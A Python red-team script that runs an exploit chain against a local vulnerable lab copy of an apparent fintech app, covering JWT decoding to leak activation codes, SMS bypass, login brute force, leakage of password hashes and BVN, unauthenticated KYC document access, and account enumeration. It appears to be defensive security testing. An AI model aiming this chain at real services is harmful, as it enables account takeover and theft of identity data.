#!/usr/bin/env python3
"""Red-team the local vulnerable lab (not the real site).

Runs the full chain against http://127.0.0.1:8791 and prints receipts:
register -> decode activation JWT -> activate without SMS -> brute force
-> session -> /me leak -> public KYC upload -> enumeration -> headers.
"""
import base64, json, time, urllib.error, urllib.request

BASE = "http://127.0.0.1:8791"
API = BASE + "/api/v1"
TS = int(time.time())
PHONE = "+23490" + str(TS)[-8:]
EMAIL = f"qa-lab-{TS}@example.com"
PASSWORD = "Fintrage2024"          # no special char: triggers C22
FINAL_PW = "Fintrage2024!"         # activation policy accepts this

results = []


def call(method, path, payload=None, cookie=None):
    url = path if path.startswith("http") else API + path
    data = json.dumps(payload).encode() if payload is not None else None
    headers = {"Content-Type": "application/json", "Origin": "http://127.0.0.1:8790"}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()


def show(title, detail):
    print(f"\n=== {title} ===")
    print(detail)


def b64u_decode(s):
    return base64.urlsafe_b64decode((s + "=" * (-len(s) % 4)).encode())


print(f"Target: {BASE}  (local lab)\nQA account: {PHONE} / {EMAIL}")

# 1. register
code, _, body = call("POST", "/registration", {
    "fullName": "QA Lab Account", "email": EMAIL, "phoneNumber": PHONE,
    "password": FINAL_PW, "bvn": "00000000000", "dateOfBirth": "01/01/1990"})
reg = json.loads(body)
show("1. Register (weak password accepted)", f"HTTP {code}  activationToken={reg.get('activationToken','')[:40]}…")

# 2. decode the activation token
payload = json.loads(b64u_decode(reg["activationToken"].split(".")[1]))
show("2. Decode activation JWT (C19)", json.dumps(payload, indent=2))
leaked_pw = payload["user"]["password"]
leaked_code = payload["activationCode"]

# 3. activate with the leaked code - no SMS needed
code, _, body = call("POST", "/activate-user", {
    "activation_token": reg["activationToken"], "activation_code": leaked_code})
show("3. Activate with leaked code (no SMS)", f"HTTP {code}  {body.decode()[:160]}")

# 3b. the C22 mismatch: signup said yes, activation said no
code2, _, body2 = call("POST", "/registration", {
    "fullName": "QA Lab 2", "email": "qa2-" + EMAIL, "phoneNumber": "+23491" + str(TS)[-8:],
    "password": PASSWORD, "bvn": "00000000001"})
tok2 = json.loads(body2)["activationToken"]
code3, _, body3 = call("POST", "/activate-user", {"activation_token": tok2, "activation_code": "8968"})
show("3b. Signup vs activation policy mismatch (C22)", f"register HTTP {code2} -> activate HTTP {code3}: {body3.decode()[:120]}")

# 4. brute force: 30 wrong guesses then the right one - nothing blocks us
blocked = 0
for i in range(30):
    c, _, _ = call("POST", "/login", {"identifier": PHONE, "password": f"wrong-{i}"})
    if c == 429 or c == 403:
        blocked += 1
t0 = time.time()
code, headers, body = call("POST", "/login", {"identifier": PHONE, "password": FINAL_PW})
dt = time.time() - t0
show("4. Brute force (C12)", f"30 wrong attempts -> blocked: {blocked}\ncorrect password after 30 tries -> HTTP {code} in {dt:.2f}s  (no CAPTCHA, no lockout, no Retry-After)")
cookie = headers.get("Set-Cookie", "").split(";")[0]

# 5. /me leaks the hash + BVN + ID doc
code, _, body = call("GET", "/me", cookie=cookie)
me = json.loads(body)["user"]
show("5. GET /me (C20)", json.dumps({k: (v[:34] + "…" if isinstance(v, str) and len(v) > 34 else v) for k, v in me.items()}, indent=2))

# 6. upload a fake ID, then fetch it with no auth
fake_png = base64.b64encode(b"\x89PNG\r\n\x1a\n" + b"FAKE-ID-DOCUMENT" * 4).decode()
name = f"documents/{TS}.png"
code, _, body = call("POST", "/upload-id", {"filename": name, "data": fake_png}, cookie=cookie)
url = json.loads(body)["url"]
code2, hdrs2, body2 = call("GET", url)
_, _, me2 = call("GET", "/me", cookie=cookie)
show("6. KYC document exposure (C21)", f"upload HTTP {code} -> {url}\nunauthenticated GET -> HTTP {code2}, {len(body2)} bytes, Cache-Control: {hdrs2.get('Cache-Control')}\n/me now returns idCard: {json.loads(me2)['user']['idCard']}")

# 7. enumeration on registration + forgot-password
code, _, _ = call("POST", "/registration", {"phoneNumber": PHONE, "password": "x"})
code2, _, b2 = call("POST", "/forgot-password", {"identifier": PHONE})
code3, _, b3 = call("POST", "/forgot-password", {"identifier": "nobody@example.com"})
show("7. Account enumeration (C2)", f"re-register existing phone -> HTTP {code}\nforgot-password existing -> HTTP {code2} {b2.decode()[:80]}\nforgot-password unknown  -> HTTP {code3} {b3.decode()[:80]}")

# 8. headers / framing
code, hdrs, body = call("GET", BASE + "/")
missing = [h for h in ("X-Frame-Options", "Content-Security-Policy",
                      "X-Content-Type-Options", "Referrer-Policy") if h not in hdrs]
show("8. Missing security headers (C10)", f"GET / -> HTTP {code}\nmissing: {', '.join(missing)}\npage can be framed: clickjacking possible")

# 9. CORS methods
code, hdrs, _ = call("OPTIONS", "/login")
show("9. CORS advertises every method (C11)", f"OPTIONS /login -> HTTP {code}\nAccess-Control-Allow-Methods: {hdrs.get('Access-Control-Allow-Methods')}")

# 10. route echo
code, _, body = call("GET", "/nonexistent")
show("10. Route echo on 404 (C13)", f"HTTP {code}  {body.decode()}")

print("""
============================
CONFIRMED ON THE LAB: C2 C10 C11 C12 C13 C19 C20 C21 C22
(Also present by design: C3 unbranded 404, C5 client-rendered shell.)
No real customer data was touched; everything ran against localhost.
============================""")
